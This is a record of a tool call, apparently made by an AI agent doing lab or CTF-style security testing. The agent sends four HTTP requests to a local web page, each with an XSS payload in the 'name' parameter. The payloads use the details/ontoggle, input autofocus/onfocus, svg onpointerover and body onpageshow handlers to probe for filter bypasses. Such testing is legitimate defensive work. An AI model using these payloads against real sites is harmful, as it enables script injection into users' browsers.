# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"p_details_ontoggle","params":{"identifier":"p_details_ontoggle","max-body-size":2048,"query":{"name":"\u003cdetails open ontoggle=alert('XSS')\u003e"},"timeout":15,"url":"http://127.0.0.1:33052/page"},"reason":"测试 details/ontoggle 自动触发","tool_name":"do_http_request"},{"identifier":"p_input_autofocus_onfocus","params":{"identifier":"p_input_autofocus_onfocus","max-body-size":2048,"query":{"name":"\u003cinput autofocus onfocus=alert('XSS')\u003e"},"timeout":15,"url":"http://127.0.0.1:33052/page"},"reason":"测试 autofocus/onfocus 自动触发","tool_name":"do_http_request"},{"identifier":"p_svg_onpointerover","params":{"identifier":"p_svg_onpointerover","max-body-size":2048,"query":{"name":"\u003csvg onpointerover=alert('XSS')\u003e"},"timeout":15,"url":"http://127.0.0.1:33052/page"},"reason":"测试 onpointerover 是否被过滤","tool_name":"do_http_request"},{"identifier":"p_body_onpageshow","params":{"identifier":"p_body_onpageshow","max-body-size":2048,"query":{"name":"\u003cbody onpageshow=alert('XSS')\u003e"},"timeout":15,"url":"http://127.0.0.1:33052/page"},"reason":"测试 onpageshow 自动触发","tool_name":"do_http_request"}],"identifier":"probe_event_handler_bypass"}
```

